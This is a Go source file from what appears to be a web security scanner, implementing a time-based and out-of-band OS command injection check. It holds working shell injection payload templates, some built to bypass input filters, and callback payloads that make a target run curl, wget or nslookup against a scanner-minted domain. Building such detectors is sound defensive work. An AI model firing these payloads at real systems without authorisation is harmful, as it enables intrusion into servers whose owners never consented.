// tachyon/internal/checks/cmdinjection.go
//
// C-002 — Time-based OS command injection.
//
// Rationale: error-based cmd injection barely exists in modern apps —
// output is almost never reflected back. But if an app concatenates
// user input into a shell command, a sleep payload is universally
// detectable: the request hangs, period. So we use the same statistical
// timing approach from S-002 (blind SQLi) but with shell sleep syntax.
//
// Payloads target both POSIX and Windows, and cover the main metacharacter
// paths: `;`, `&&`, `||`, `|`, backticks, $(...), newline-injection.
//
// C-001 is reserved for the static Crawl check; this is C-002 to avoid
// collision.
//
// Gated behind -A: the default is three 5-second sleeps per (param,payload)
// combo, which adds up quickly. The cap `SleepSeconds=4` keeps per-payload
// cost manageable while still being comfortably above baseline jitter.

package checks

import (
	"context"
	"fmt"
	"net/url"
	"sort"
	"time"

	"github.com/Zer0Daemon/tachyon/internal/engine"
	"github.com/Zer0Daemon/tachyon/internal/httpx"
	"github.com/Zer0Daemon/tachyon/internal/oob"
	"github.com/Zer0Daemon/tachyon/types"
)

type CmdInjection struct {
	SleepSeconds int
	Trials       int
}

func NewCmdInjection() *CmdInjection {
	return &CmdInjection{SleepSeconds: 4, Trials: 2}
}

func (c *CmdInjection) ID() string          { return "C-002" }
func (c *CmdInjection) Name() string        { return "Command Injection (time-based)" }
func (c *CmdInjection) Description() string { return "Detects OS command injection via shell sleep payloads and RTT differential" }

// shellPayload carries a payload template with a `%d` slot for sleep length
// and a `%s` slot for OS-specific sleep syntax filled in by the runner.
type shellPayload struct {
	name     string
	template string // contains %s where the sleep invocation goes
}

// sleepForms is the set of sleep invocations we rotate through.
// Linux: `sleep N`. Windows: `ping -n N 127.0.0.1` (takes ~N-1s, close enough
// for detection when N is 4+). `timeout /t N` is a cleaner Windows option
// but requires a console, which CGI-style execution often lacks.
var sleepForms = map[string]string{
	"posix":   "sleep %d",
	"windows": "ping -n %d 127.0.0.1",
}

// cmdOOBTemplates are fire-and-forget payloads for out-of-band detection.
// Each %s is replaced with a minted OOB domain. We run these alongside the
// timing loop so a scan catches apps that exec shell but suppress timing
// (e.g. background-queued jobs where the HTTP response returns before the
// shell child finishes). Mix of POSIX and Windows forms — nslookup exists
// on both and is the most reliable single-binary exfil for DNS-only OOB.
var cmdOOBTemplates = []string{
	"; curl http://%s",
	" && curl http://%s",
	" | curl http://%s",
	"; wget -qO- http://%s",
	"`curl http://%s`",
	"$(curl http://%s)",
	"; nslookup %s",
	"\n curl http://%s",
	"& nslookup %s",
	" && nslookup %s",
}

// Payload templates. %s is replaced with one of sleepForms, then %d inside
// that is replaced with the sleep length.
var cmdPayloadTemplates = []shellPayload{
	{name: "semicolon", template: "; %s"},
	{name: "double-amp", template: " && %s"},
	{name: "double-pipe", template: " || %s"},
	{name: "pipe", template: " | %s"},
	{name: "backtick", template: "`%s`"},
	{name: "dollar-paren", template: "$(%s)"},
	{name: "newline", template: "\n%s"},
	{name: "cr-newline", template: "\r\n%s"},
	// Prefix with a benign token so the full command string often survives
	// shallow input filters looking for leading metacharacters.
	{name: "prefix-a-semi", template: "a; %s"},
	{name: "prefix-a-amp", template: "a && %s"},
}

func (c *CmdInjection) Run(ctx context.Context, client *httpx.Client, ep engine.Endpoint) ([]types.Finding, []engine.Endpoint, error) {
	if c.SleepSeconds <= 0 {
		c.SleepSeconds = 4
	}
	if c.Trials < 2 {
		c.Trials = 2
	}

	base, err := url.Parse(ep.URL)
	if err != nil {
		return nil, nil, nil
	}

	// Budget check: param count × payload count × sleep × trials can explode
	// fast. Require at least `Trials*SleepSeconds + 2s` of headroom per combo.
	need := time.Duration(c.Trials*c.SleepSeconds+2) * time.Second
	if deadline, ok := ctx.Deadline(); ok && time.Until(deadline) < need {
		return nil, nil, nil
	}

	params := ExtractParams(base)
	names := make([]string, 0, len(params))
	for _, p := range params {
		names = append(names, p.Name)
	}

	// Fire OOB probes first. These are fire-and-forget — the scanner's
	// interaction collector correlates any callbacks into OOB-001
	// findings asynchronously, independent of the timing loop below.
	c.fireOOB(ctx, client, base, names)

	baseline := c.measureBaseline(ctx, client, ep.URL)
	if baseline.count < 2 {
		return nil, nil, nil
	}

	for _, p := range params {
		for _, osKind := range []string{"posix", "windows"} {
			sleepCmd := fmt.Sprintf(sleepForms[osKind], c.SleepSeconds)
			for _, tmpl := range cmdPayloadTemplates {
				if ctx.Err() != nil {
					return nil, nil, nil
				}
				payload := fmt.Sprintf(tmpl.template, sleepCmd)
				if f := c.probe(ctx, client, base, p, tmpl.name, osKind, payload, baseline); f != nil {
					return []types.Finding{*f}, nil, nil
				}
				if deadline, ok := ctx.Deadline(); ok && time.Until(deadline) < need {
					return nil, nil, nil
				}
			}
		}
	}
	return nil, nil, nil
}

// fireOOB iterates (params × cmdOOBTemplates), mints one OOB payload per
// combo, and sends a single GET. It does not read or time the response —
// confirmation arrives asynchronously on the provider's Interactions()
// channel and is turned into an OOB-001 finding by the scanner.
func (c *CmdInjection) fireOOB(ctx context.Context, client *httpx.Client, base *url.URL, params []string) {
	provider := client.OOB()
	if provider == nil || !provider.Enabled() {
		return
	}
	for _, param := range params {
		for _, tmpl := range cmdOOBTemplates {
			if ctx.Err() != nil {
				return
			}
			payload, ok := oob.MintFor(provider, oob.Context{
				CheckID: "C-002",
				URL:     base.String(),
				Method:  "GET",
				Param:   param,
			})
			if !ok {
				return
			}
			injected := fmt.Sprintf(tmpl, payload.Domain)
			u := *base
			q := u.Query()
			q.Set(param, injected)
			q.Set("_tachyon", randomHex(6))
			u.RawQuery = q.Encode()
			_, _ = client.Get(ctx, u.String())
		}
	}
}

// ---------------------------------------------------------------------------
// Measurement
// ---------------------------------------------------------------------------

type cmdSample struct {
	median time.Duration
	// mad is the median absolute deviation — a robust spread estimator
	// that is not fooled by a single slow request. We use it (rather
	// than stddev) as the noise floor for variance checks because a
	// localhost connection-setup spike can blow up stddev to multiple
	// seconds and mask real findings.
	mad   time.Duration
	count int
}

func (c *CmdInjection) measureBaseline(ctx context.Context, client *httpx.Client, target string) cmdSample {
	// 5 probes — first is discarded as a connection-warmup hit, leaving
	// 4 samples. That's the minimum at which stddev (used downstream
	// as a jitter floor) is statistically meaningful; with fewer
	// samples a single localhost scheduling spike could fabricate a
	// "noise floor" of multiple seconds and mask real findings.
	const n = 5
	samples := make([]time.Duration, 0, n)
	for i := 0; i < n; i++ {
		t0 := time.Now()
		_, err := client.Get(ctx, target)
		rtt := time.Since(t0)
		if err != nil {
			continue
		}
		if i == 0 {
			continue
		}
		samples = append(samples, rtt)
	}
	return computeCmdStats(samples)
}

func (c *CmdInjection) probe(
	ctx context.Context,
	client *httpx.Client,
	base *url.URL,
	p Param, payloadName, osKind, payload string,
	baseline cmdSample,
) *types.Finding {
	param := p.Name
	u := *base
	q := u.Query()
	q.Set(p.Name, payload)
	q.Set("_tachyon", randomHex(6))
	u.RawQuery = q.Encode()
	target := u.String()

	samples := make([]time.Duration, 0, c.Trials)
	for i := 0; i < c.Trials; i++ {
		if ctx.Err() != nil {
			return nil
		}
		t0 := time.Now()
		_, err := client.Get(ctx, target)
		rtt := time.Since(t0)
		if err != nil {
			continue
		}
		samples = append(samples, rtt)
	}
	if len(samples) < 2 {
		return nil
	}
	inj := computeCmdStats(samples)

	// Windows `ping -n N 127.0.0.1` takes ~(N-1) seconds, so relax the
	// required delta for Windows payloads.
	want := time.Duration(float64(c.SleepSeconds)*0.8*float64(time.Second))
	if osKind == "windows" {
		want = time.Duration(float64(c.SleepSeconds-1)*0.8*float64(time.Second))
		if want < 1500*time.Millisecond {
			want = 1500 * time.Millisecond
		}
	}
	delta := inj.median - baseline.median
	if delta < want {
		return nil
	}
	// Variance check using MAD (median absolute deviation) — robust
	// to a single slow baseline sample. 4×MAD is the noise band; if
	// the delta is within it the timing signal is indistinguishable
	// from natural jitter.
	if baseline.count >= 4 && baseline.mad > 0 && delta < 4*baseline.mad {
		return nil
	}

	return &types.Finding{
		VulnerabilityID: "C-002",
		Severity:        "CRITICAL",
		Description:     fmt.Sprintf("OS command injection at %s (param=%s, os=%s, pattern=%s)", base.String(), param, osKind, payloadName),
		Remediation:     "Never pass user input to a shell. Use language-native APIs (exec with arg arrays) and validate input against a strict allow-list.",
		Request:         types.ScanRequest{URL: target, Method: "GET"},
		Verification: types.Verification{
			Status:     "verified",
			Confidence: 0.93,
			Method:     "time-based-differential",
		},
		Evidence: []types.Evidence{{
			Step:       "baseline",
			Title:      "Baseline RTT",
			URL:        base.String(),
			Notes:      fmt.Sprintf("median=%s mad=%s n=%d", baseline.median, baseline.mad, baseline.count),
			StatusCode: 0,
		}, {
			Step:       "trigger",
			Title:      "Shell sleep payload",
			URL:        target,
			Snippet:    fmt.Sprintf("%d-trial median=%s delta=%s", inj.count, inj.median, delta),
			Notes:      fmt.Sprintf("param=%s os=%s pattern=%s payload=%q", param, osKind, payloadName, payload),
			StatusCode: 0,
		}},
	}
}

// ---------------------------------------------------------------------------
// Local stats helper (keeps this check self-contained; mirror of blindsqli's)
// ---------------------------------------------------------------------------

func computeCmdStats(samples []time.Duration) cmdSample {
	if len(samples) == 0 {
		return cmdSample{}
	}
	sorted := make([]time.Duration, len(samples))
	copy(sorted, samples)
	sort.Slice(sorted, func(i, j int) bool { return sorted[i] < sorted[j] })
	med := sorted[len(sorted)/2]

	devs := make([]time.Duration, len(samples))
	for i, s := range samples {
		d := s - med
		if d < 0 {
			d = -d
		}
		devs[i] = d
	}
	sort.Slice(devs, func(i, j int) bool { return devs[i] < devs[j] })
	mad := devs[len(devs)/2]
	return cmdSample{median: med, mad: mad, count: len(samples)}
}
